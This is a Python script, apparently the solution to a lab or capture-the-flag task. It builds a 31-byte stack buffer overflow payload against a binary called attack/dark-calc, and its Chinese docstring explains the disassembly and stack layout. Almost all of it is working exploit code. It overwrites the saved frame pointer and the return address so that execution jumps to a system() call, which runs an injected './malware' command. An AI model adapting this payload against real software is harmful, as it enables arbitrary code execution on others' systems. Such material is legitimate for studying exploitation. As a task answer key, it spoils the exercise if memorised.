#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

栈帧（objdump -d attack/dark-calc，input @ 0x401977）：
    401977  55                push   rbp
    401978  48 89 e5          mov    rbp, rsp
    40197b  48 83 ec 10       sub    rsp, 0x10       ; 只留 16 字节，没有额外 padding
    401993  48 8d 45 f0       lea    rax, [rbp-0x10] ; expression 起始 = rbp-0x10
    40199a  e8 ..             call   gets@plt
    4019d5  c9                leave
    4019d6  c3                ret

    [rbp-0x10 .. rbp)    expression[16]
    [rbp+0x00 .. rbp+8)  saved rbp         <- 距 expression 起始 0x10
    [rbp+0x08 .. rbp+16) return address    <- 距 expression 起始 0x18

填充 0x10 字节只够打到 saved rbp，必须填到 0x18 才碰到返回地址。

payload 布局（刻意停在 31 字节）：
    0x00..0x10   './malware;#' + 'A'*5   表达式本身，strcpy 之后就是 command_buf
    0x10..0x18   0x721000800ff0           input 真实的 saved rbp（固定栈，值恒定）
    0x18..0x1f   0x401a6b                 返回地址 = eval+0x94
    末尾不写第 32 字节：gets() 自己会补 '\0'，正好落进 ret 槽本来就该是 0 的最高字节。
"""
import struct
import sys

CMD = b'./malware;#'                  # 真正要跑的验证程序，'#' 把后面的填充字节注释掉
FILL = b'A' * (0x10 - len(CMD))       # 补齐 expression[16] = 0x10 字节

SAVED_RBP = 0x721000800FF0            # init_fixed_stack() 映射的固定栈，每次运行都相同
RET = 0x401A6B                        # eval+0x94: mov edi, 0x6030d0 ; call system@plt

payload = CMD + FILL
payload += struct.pack('<Q', SAVED_RBP)   # [0x10..0x18) 还原 saved rbp，leave 才不崩
payload += struct.pack('<Q', RET)[:7]     # [0x18..0x1f) 只写 7 字节，最高字节保持 0x00

assert len(payload) == 31, len(payload)
sys.stdout.buffer.write(payload)
